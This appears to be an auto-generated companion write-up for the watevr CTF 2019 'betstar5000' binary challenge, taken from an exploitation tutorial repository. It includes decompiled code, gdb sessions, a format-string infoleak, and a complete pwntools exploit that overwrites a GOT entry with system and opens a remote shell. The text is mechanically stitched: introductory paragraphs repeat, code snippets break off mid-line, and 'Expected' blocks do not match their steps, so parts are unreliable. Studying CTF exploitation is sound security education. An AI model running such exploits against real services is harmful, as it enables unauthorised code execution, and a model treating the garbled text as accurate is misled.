# Watevr ctf 2019 betstar5000

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-79789CC384EFAFFD`
> Repository: guyinatuxedo/nightmare
> Original path: modules/10-fmt_strings/watevrctf19_betstar/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/10-fmt_strings/watevrctf19_betstar/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

When we take a look at the function at pie offset 0xb17 in ghidra (although Ghidra rebases it to 0x10b17) we see this: So we can see some things here regarding this binary. We see that it allocates some space, and allows us to write user names to it. We also see that that there is some sort of jump function happening at the end. While I reversed this, I found several different bugs. In addition to that there was a lot of functionality in the binary that I didn't reverse out fully. However due to the constraints of code, I only ended up using a single bug. That bug was within the function responsible for playing a game, at pie offset 0x831 (ghidra rebased it to 0x10831): We can see that there

## Concept

When we take a look at the function at pie offset 0xb17 in ghidra (although Ghidra rebases it to 0x10b17) we see this: So we can see some things here regarding this binary. We see that it allocates some space, and allows us to write user names to it. We also see that that there is some sort of jump function happening at the end. While I reversed this, I found several different bugs. In addition to that there was a lot of functionality in the binary that I didn't reverse out fully. However due to the constraints of code, I only ended up using a single bug. That bug was within the function responsible for playing a game, at pie offset 0x831 (ghidra rebased it to 0x10831): We can see that there

## Objective

Reproduce the documented solution for Watevr ctf 2019 betstar5000 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reversing
- Reversing (command 2)
- Infoleak
- Infoleak (command 2)

## Tools

python, pwntools, gdb, checksec, strings, file, ghidra

## Phases

### analysis: Reversing

When we take a look at the function at pie offset 0xb17 in ghidra (although Ghidra rebases it to 0x10b17) we see this: So we can see some things here regarding this binary. We see that it allocates some space, and allows us to write user names to it. We also see that that there is some sort of jump function happening at the end. While I reversed this, I found several different bugs. In addition to that there was a lot of functionality in the binary that I didn't reverse out fully. However due to

Documented artifact:
/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

void basicallyMain(void)

{
  void **ptrz;
  uint __seed;
  void *innerPtr;
  int in_GS_OFFSET;
  time_t local_4c;
  undefined4 local_48;
  int players;
  int i;
  void *ptr;
  uint menuOption;
  char acStack46 [10];
  undefined4 local_24;
  undefined *puStack20;
 
  puStack20 = &stack0x00000004;
  local_24 = *(undefined4 *)(in_GS_OFFSET + 0x14);
  __seed = time(&local_4c);
  srand(__seed);
  local_48 = 0;
  puts("Welcome to the ultimate betting service.");
  printf("%s","Enter the amount of players: ");
  fgets(acStack46,3,stdin);
  players = atoi(acStack46);
  ptr = malloc((players + 6) * 8);
  i = 0;
  while (i < players) {
    ptrz = (void **)(i * 8 + (int)ptr);
    innerPtr = malloc(4);
    *ptrz = innerPtr;
    printf("%s","Name: ");
    fgets(*(char **)((int)ptr + i * 8),10,stdin);
    strtok(*(char **)((int)ptr + i * 8),"\n");
    i = i + 1;
  }
  printf("%s","Alrigh

**Expected:** printf(acStack80);

### analysis: Reversing (command 2)

When we take a look at the function at pie offset 0xb17 in ghidra (although Ghidra rebases it to 0x10b17) we see this: So we can see some things here regarding this binary. We see that it allocates some space, and allows us to write user names to it. We also see that that there is some sort of jump function happening at the end. While I reversed this, I found several different bugs. In addition to that there was a lot of functionality in the binary that I didn't reverse out fully. However due to

Documented artifact:
/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

void playRound(int param_1)

{
  int numPlayers;
  int iVar1;
  char *__nptr;
  int iVar2;
  uint uVar3;
  uint uVar4;
  int in_GS_OFFSET;
  int local_74;
  int local_70;
  int i;
  char local_5a [5];
  char local_55 [5];
  char acStack80 [64];
  int local_10;
 
  local_10 = *(int *)(in_GS_OFFSET + 0x14);
  fflush(stdout);
  printf("%s","Amount of players playing this round: ");
  fgets(local_5a,5,stdin);
  numPlayers = atoi(local_5a);
  puts("Each player makes a bet between 0 -> 100, the one who lands closest win the round!");
  iVar1 = rand();
  local_74 = -1;
  local_70 = 100;
  i = 0;
  while (i > 0x1f;
    if ((int)((uVar3 ^ uVar4) - uVar4) < local_70) {
      local_74 = i;
      strcpy(acStack80,*(char **)(param_1 + i * 8));
      local_70 = iVar2;
    }
    i = i + 1;
  }
  printf("%s","And the winner is *drumroll*: ");
  printf(acStack80);
  *(int *)(param_1 + local_

**Expected:** printf(acStack80);

### analysis: Infoleak

Let's take a look at how we are doing the PIE and LIBC infoleak. So we can see the addresses the we leaked are 0x5655605c (the string in the binary And the winner is *drumroll*: ), and 0xf7fb55c0 (libc STDIN). Notice how these addresses are the first two addresses we can leak with the fmt string %x.%x, and that these two addresses are the first two values below our format string %x.%x, which is at the top of the stack. This isn't a coincidence. We can reliably use this as a remote infoleak for b

Documented artifact:
gef➤  vmmap
Start      End        Offset     Perm Path
0x56555000 0x56557000 0x00000000 r-x /home/guyinatuxedo/Desktop/betstar/betstar5000
0x56557000 0x56558000 0x00001000 rw- /home/guyinatuxedo/Desktop/betstar/betstar5000
0x56558000 0x5657a000 0x00000000 rw- [heap]
0xf7ddd000 0xf7fb2000 0x00000000 r-x /lib/i386-linux-gnu/libc-2.27.so
0xf7fb2000 0xf7fb3000 0x001d5000 --- /lib/i386-linux-gnu/libc-2.27.so
0xf7fb3000 0xf7fb5000 0x001d5000 r-- /lib/i386-linux-gnu/libc-2.27.so
0xf7fb5000 0xf7fb6000 0x001d7000 rw- /lib/i386-linux-gnu/libc-2.27.so
0xf7fb6000 0xf7fb9000 0x00000000 rw-
0xf7fd0000 0xf7fd2000 0x00000000 rw-
0xf7fd2000 0xf7fd5000 0x00000000 r-- [vvar]
0xf7fd5000 0xf7fd6000 0x00000000 r-x [vdso]
0xf7fd6000 0xf7ffc000 0x00000000 r-x /lib/i386-linux-gnu/ld-2.27.so
0xf7ffc000 0xf7ffd000 0x00025000 r-- /lib/i386-linux-gnu/ld-2.27.so
0xf7ffd000 0xf7ffe000 0x00026000 rw- /lib/i386-linux-gnu/ld-2.27.so
0xfffdd000 0xffffe000 0x00000000 rw- [stack]

**Expected:** gef➤  pie b *0x9df
gef➤  pie run
Stopped due to shared library event (no libraries added or removed)
Welcome to the ultimate betting service.
Enter the amount of players: 1
Name: %x.%x
Alright, now let's start!
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
1
Amount of players playing this round: 1
Each player makes a bet between 0 -> 100, the one who lands closest win the round!
%x.%x's bet: 1

Breakpoint 1, 0x565559df in ?? ()
[+] base address 0x56555000
[ Legend: Modified register | Code | Heap | Stack | String ]
────────────────────────────────────────────────────────────────────────────────────── registers ────
$eax   : 0xffffd06c  →  "%x.%x"
$ebx   : 0x56557540  →  0x0000242c (",$"?)
$ecx   : 0x0       
$edx   : 0xf7fb6890  →  0x00000000
$esp   : 0xffffd020  →  0xffffd06c  →  "%x.%x"
$ebp   : 0xffffd0b8  →  0xffffd118  →  0x00000000
$esi   : 0x56558980  →  0x565589c0  →  "%x.%x"
$edi   : 0x0       
$eip   : 0x565559df  →   call 0x565555a0 <

### analysis: Infoleak (command 2)

Let's take a look at how we are doing the PIE and LIBC infoleak. So we can see the addresses the we leaked are 0x5655605c (the string in the binary And the winner is *drumroll*: ), and 0xf7fb55c0 (libc STDIN). Notice how these addresses are the first two addresses we can leak with the fmt string %x.%x, and that these two addresses are the first two values below our format string %x.%x, which is at the top of the stack. This isn't a coincidence. We can reliably use this as a remote infoleak for b

Documented artifact:
>>> hex(0x5655605c - 0x56555000)
'0x105c'
>>> hex(0xf7fb55c0 - 0xf7ddd000)
'0x1d85c0'

**Expected:** gef➤  pie b *0x9df
gef➤  pie run
Stopped due to shared library event (no libraries added or removed)
Welcome to the ultimate betting service.
Enter the amount of players: 1
Name: %x.%x
Alright, now let's start!
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
1
Amount of players playing this round: 1
Each player makes a bet between 0 -> 100, the one who lands closest win the round!
%x.%x's bet: 1

Breakpoint 1, 0x565559df in ?? ()
[+] base address 0x56555000
[ Legend: Modified register | Code | Heap | Stack | String ]
────────────────────────────────────────────────────────────────────────────────────── registers ────
$eax   : 0xffffd06c  →  "%x.%x"
$ebx   : 0x56557540  →  0x0000242c (",$"?)
$ecx   : 0x0       
$edx   : 0xf7fb6890  →  0x00000000
$esp   : 0xffffd020  →  0xffffd06c  →  "%x.%x"
$ebp   : 0xffffd0b8  →  0xffffd118  →  0x00000000
$esi   : 0x56558980  →  0x565589c0  →  "%x.%x"
$edi   : 0x0       
$eip   : 0x565559df  →   call 0x565555a0 <

### analysis: Setting up the fmt string

Now that we have the infoleaks, the only thing left is to set up the format strings. However in order to do this, we will need to jump through some hoops first. When I was trying to land this bug, I had some issues with the size constraints on the format string. In order to get the amount of characters to the vulnerable printf in order to do the got overwrite properly, I had to exploit some other bugs. Essentially we will merge two names together, to give us one large name which will act us our

Documented artifact:
gef➤  r
Starting program: /home/guyinatuxedo/Desktop/betstar/betstar5000
Welcome to the ultimate betting service.
Enter the amount of players: 0
Alright, now let's start!
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
3
Welcome new player!
Please enter your name: 00000000000000000

1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
3
Welcome new player!
Please enter your name: 11111111111111111

1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
3
Welcome new player!
Please enter your name: 22222222222222222

1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
3
Welcome new player!
Please enter your name: 33333333333333333

1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
3
Welcome new player!
Please enter your name: 44444444444444444

1. Play a round
2. View scores
3. Add a latecom

**Expected:** gef➤  search-pattern 0000000
[+] Searching '0000000' in memory
[+] In '[heap]'(0x56558000-0x5657a000), permission=rw-
  0x565589c0 - 0x565589c7  →   "0000000[...]"
[+] In '/lib/i386-linux-gnu/libc-2.27.so'(0xf7ddd000-0xf7fb2000), permission=r-x
  0xf7f5633c - 0xf7f5634c  →   "0000000000000000"
  0xf7f56343 - 0xf7f5634c  →   "000000000"
gef➤  x/40x 0x565589b0
0x565589b0:    0x00000000    0x00000000    0x00000000    0x00000011
0x565589c0:    0x30303030    0x30303030    0x30303030    0x00000011
0x565589d0:    0x31313131    0x31313131    0x31313131    0x00000011
0x565589e0:    0x32323232    0x32323232    0x32323232    0x00000011
0x565589f0:    0x33333333    0x33333333    0x33333333    0x00000011
0x56558a00:    0x34343434    0x34343434    0x34343434    0x34343434
0x56558a10:    0x00000034    0x00000000    0x00000000    0x00000000
0x56558a20:    0x00000000    0x00000000    0x00000000    0x00000000
0x56558a30:    0x00000000    0x00000000    0x00000000    0x00000000
0x56558a40:    0x00000000  
...
gef➤  c
Continuing.
4
Which player index should i change:
2
Enter new name: 55555555555555555

1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
I think you m

### analysis: Setting up the fmt string (command 2)

Now that we have the infoleaks, the only thing left is to set up the format strings. However in order to do this, we will need to jump through some hoops first. When I was trying to land this bug, I had some issues with the size constraints on the format string. In order to get the amount of characters to the vulnerable printf in order to do the got overwrite properly, I had to exploit some other bugs. Essentially we will merge two names together, to give us one large name which will act us our

Documented artifact:
gef➤  x/40x 0x565589b0
0x565589b0:    0x00000000    0x00000000    0x00000000    0x00000011
0x565589c0:    0x30303030    0x30303030    0x30303030    0x00000011
0x565589d0:    0x31313131    0x31313131    0x31313131    0x00000011
0x565589e0:    0x35353535    0x35353535    0x35353535    0x35353535
0x565589f0:    0x33330035    0x33333333    0x33333333    0x00000011
0x56558a00:    0x34343434    0x34343434    0x34343434    0x34343434
0x56558a10:    0x00000034    0x00000000    0x00000000    0x00000000
0x56558a20:    0x00000000    0x00000000    0x00000000    0x00000000
0x56558a30:    0x00000000    0x00000000    0x00000000    0x00000000
0x56558a40:    0x00000000    0x00000000    0x00000000    0x00000000
gef➤  c
Continuing.
4
Which player index should i change:
3
Enter new name: 66666666666666666

1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
I think you missed a key there

1. Play a round
2. View scores
3. Add a latecommer
4. Edit pl

**Expected:** gef➤  search-pattern 0000000
[+] Searching '0000000' in memory
[+] In '[heap]'(0x56558000-0x5657a000), permission=rw-
  0x565589c0 - 0x565589c7  →   "0000000[...]"
[+] In '/lib/i386-linux-gnu/libc-2.27.so'(0xf7ddd000-0xf7fb2000), permission=r-x
  0xf7f5633c - 0xf7f5634c  →   "0000000000000000"
  0xf7f56343 - 0xf7f5634c  →   "000000000"
gef➤  x/40x 0x565589b0
0x565589b0:    0x00000000    0x00000000    0x00000000    0x00000011
0x565589c0:    0x30303030    0x30303030    0x30303030    0x00000011
0x565589d0:    0x31313131    0x31313131    0x31313131    0x00000011
0x565589e0:    0x32323232    0x32323232    0x32323232    0x00000011
0x565589f0:    0x33333333    0x33333333    0x33333333    0x00000011
0x56558a00:    0x34343434    0x34343434    0x34343434    0x34343434
0x56558a10:    0x00000034    0x00000000    0x00000000    0x00000000
0x56558a20:    0x00000000    0x00000000    0x00000000    0x00000000
0x56558a30:    0x00000000    0x00000000    0x00000000    0x00000000
0x56558a40:    0x00000000  
...
gef➤  c
Continuing.
4
Which player index should i change:
2
Enter new name: 55555555555555555

1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
I think you m

### analysis: Executing the format string

Now when we execute the format string, we first calculate the got address of atoi, and the libc address of system. Then we just calculate the value we need to write, and print that many bytes. You can look at the exploit for how exactly this works. Now for where the start of our input will end up on the stack with relation to the format string, we can see specifically that they will end up at spot 19: Now for our format string spot 1 is 0xffffd024. Spot 19 would be 0xffffd024 + (4*18) = 0xffffd0

Documented artifact:
gef➤  x/w 0xffffd06c
0xffffd06c:    0x30303030
gef➤  c
Continuing.
And the winner is *drumroll*: 0000.30303030
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game

**Expected:** gef➤  pie b *0x9df
gef➤  pie run
Stopped due to shared library event (no libraries added or removed)
Welcome to the ultimate betting service.
Enter the amount of players: 0
Alright, now let's start!
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
3
Welcome new player!
Please enter your name: 0000.%19$x

1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
1
Amount of players playing this round: 1
Each player makes a bet between 0 -> 100, the one who lands closest win the round!
0000.%19$x's bet: 1

Breakpoint 1, 0x565559df in ?? ()
[+] base address 0x56555000
[ Legend: Modified register | Code | Heap | Stack | String ]
────────────────────────────────────────────────────────────────────────────────────── registers ────
$eax   : 0xffffd06c  →  "0000.%19$x"
$ebx   : 0x56557540  →  0x0000242c (",$"?)
$ecx   : 0x0       
$edx   : 0xf7fb6890  →  0x00000000
$esp   : 0xffffd020  →  0xffffd06c  →  "0000.%19$x"
$ebp   : 0x

### exploitation: Exploit

With that, we can put together the following exploit: When we run it: After all the bytes that get printed for the fmt string:

```text
from pwn import *

#target = process("./betstar5000")
target = remote("{target_ip}", 50000)
#gdb.attach(target)

elf = ELF("betstar5000")
libc = ELF("libc-2.27.so")

def getMenu():
    print target.recvuntil("5. End the game")

def getLeaks():
    getMenu()
    target.sendline("1")# menu
    target.sendline("1")
    target.sendline("1")
    print target.recvuntil("And the winner is *drumroll*: ")
    leak = target.recvline().strip("\n")
    return leak

def addPlayer(name):
    getMenu()
    target.sendline("3")
    raw_input()
    target.sendline(name)

def editPlayer(index, name):
    target.sendline("4")
    raw_input()

    target.sendline(str(index))
    raw_input()

    target.sendline(name)

# Get infoleaks, calculate needed addresses

target.sendline("1")
target.sendline("%x.%x")

leak = getLeaks()

pieBase = int(leak.split(".")[0], 16) - 0x105c
libcBase = int(leak.split(".")[1], 16) - 0x1d85c0
mallocHook = libcBase + libc.symbols["__malloc_hook"]
system = libcBase + libc.symbols["system"]
strtok = pieBase + 0x2584

print "pie base is: " + hex(pieBase)
print "libc base is: " + hex(libcBase)
print "malloc hook is: " + hex(mallocHook)
print "strtok: " + hex(strtok)
print "printf: " + hex(pieBase + 0x9df)

# Calculate the amount of bytes we need to print for the fmt string write

x = (system & 0xffff) - 8
y = ((system & 0xffff0000) >> 16) - (system & 0xffff)

# Make the fmt string

noop = p32(strtok) + p32(strtok + 2) + "%" + str(x) + "x%19$n" + "%" + str(y) + "x%20$n"

# Add two new players
filler = "0"*12

for i in range(0, 2):
    addPlayer(filler)

editPlayer(1, noop[0:17])
editPlayer(2, noop[16:])

# Get our fmt string to the vulnerable printf call

target.sendline("1")
target.sendline("2")
target.sendline("100")

target.sendline("1")

# Send 'sh' to be our argument to system, to get our shell

target.sendline("sh")

# Enjoy your shell

target.interactive()
```

### exploitation: Exploit (command 2)

With that, we can put together the following exploit: When we run it: After all the bytes that get printed for the fmt string:

```bash
python exploit.py
[+] Opening connection to {target_ip} on port 50000: Done
[*] '/Hackery/watev/betstar/betstar5000'
    Arch:     i386-32-little
    RELRO:    No RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] '/Hackery/watev/betstar/libc-2.27.so'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
Welcome to the ultimate betting service.
Enter the amount of players: Name: Alright, now let's start!
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game

Amount of players playing this round: Each player makes a bet between 0 -> 100, the one who lands closest win the round!
%x.%x's bet: And the winner is *drumroll*:
pie base is: 0x565ff000
libc base is: 0xf7d87000
malloc hook is: 0xf7f5f788
strtok: 0x56601584
printf: 0x565ff9df
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game

Welcome new player!
Please enter your name:
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game

[*] Switching to interactive mode

Welcome new player!
Please enter your name:
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
Which player index should i change:
Enter new name:
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
I think you missed a key there

1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
Which player index should i change:
Enter new name:
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
Amount of players playing this round: Each player makes a bet between 0 -> 100, the one who lands closest win the round!
%x.%x's bet: \x84\x15`V\x86\x15`V%16888x%19$n%46556x%20$n's bet: And the winner is *drumroll*: \x84\x15`V\x86\x15`V
```

### exploitation: Exploit (command 3)

With that, we can put together the following exploit: When we run it: After all the bytes that get printed for the fmt string:

Documented artifact:
f7f5f5c0
1. Play a round
2. View scores
3. Add a latecommer
4. Edit player name
5. End the game
$ w
 20:39:59 up 2 days,  1:40,  0 users,  load average: 0.00, 0.00, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
$ ls
bin
boot
dev
etc
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
$ cd /home/ctf
$ ls
flag.txt
service
$ cat flag.txt
<REDACTED_FLAG>
$

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/10-fmt_strings/watevrctf19_betstar/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/10-fmt_strings/watevrctf19_betstar/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
